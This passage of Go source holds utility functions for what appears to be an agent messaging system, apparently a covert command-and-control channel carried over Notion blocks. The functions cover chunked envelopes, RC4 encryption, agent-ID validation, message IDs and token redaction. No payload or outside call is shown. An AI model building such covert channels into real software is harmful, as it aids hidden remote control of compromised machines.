	if len(e.PayloadSHA256) != 64 || len(e.ChunkSHA256) != 64 {
		return errors.New("hash shape")
	}
	return nil
}
func logicalKey(e envelope) string {
	return fmt.Sprintf("%s/%d/%s/%s/%s", e.AgentID, e.Generation, e.Direction, e.Kind, e.MsgID)
}
func countAssemblies(m map[string]*chunkAssembly, agent string) int {
	n := 0
	for k := range m {
		if strings.HasPrefix(k, agent+":") {
			n++
		}
	}
	return n
}
func rc4XOR(data, key []byte) {
	var s [256]byte
	for i := 0; i < 256; i++ {
		s[i] = byte(i)
	}
	j := 0
	for i := 0; i < 256; i++ {
		j = (j + int(s[i]) + int(key[i%len(key)])) & 255
		s[i], s[j] = s[j], s[i]
	}
	i, j := 0, 0
	for k := range data {
		i = (i + 1) & 255
		j = (j + int(s[i])) & 255
		s[i], s[j] = s[j], s[i]
		data[k] ^= s[(int(s[i])+int(s[j]))&255]
	}
}

var agentIDRE = regexp.MustCompile(`^[0-9a-f]{8}$`)
var uuidRE = regexp.MustCompile(`^(?:[0-9a-fA-F]{32}|[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12})$`)

func validAgentID(s string) bool    { return agentIDRE.MatchString(strings.ToLower(s)) }
func validUUID(s string) bool       { return uuidRE.MatchString(s) }
func normalizeUUID(s string) string { return strings.ToLower(strings.ReplaceAll(s, "-", "")) }
func newMessageID() string {
	var b [16]byte
	now := time.Now().UnixNano()
	binary.LittleEndian.PutUint64(b[:8], uint64(now))
	sum := sha256.Sum256([]byte(fmt.Sprintf("%d/%p", now, &b)))
	copy(b[8:], sum[:8])
	return hex.EncodeToString(b[:])
}
func mapKeys[V any](m map[string]V) []string {
	r := make([]string, 0, len(m))
	for k := range m {
		r = append(r, k)
	}
	sort.Strings(r)
	return r
}
func blockMapKeys(m map[string]notionBlock) []string { return mapKeys(m) }
func blockMapValues(m map[string]notionBlock) []notionBlock {
	ks := mapKeys(m)
	r := make([]notionBlock, 0, len(ks))
	for _, k := range ks {
		r = append(r, m[k])
	}
	return r
}
func trimTimes(m map[string]time.Time, max int, ttl time.Duration) {
	cut := time.Now().Add(-ttl)
	for k, v := range m {
		if v.Before(cut) {
			delete(m, k)
		}
	}
	for len(m) > max {
		var oldest string
		var ot time.Time
		for k, v := range m {
			if oldest == "" || v.Before(ot) {
				oldest, ot = k, v
			}
		}
		delete(m, oldest)
	}
}
func redact(s string) string {
	if len(s) > 256 {
		return s[:256] + "..."
	}
	return strings.ReplaceAll(s, "Bearer ", "Bearer [redacted]")
}
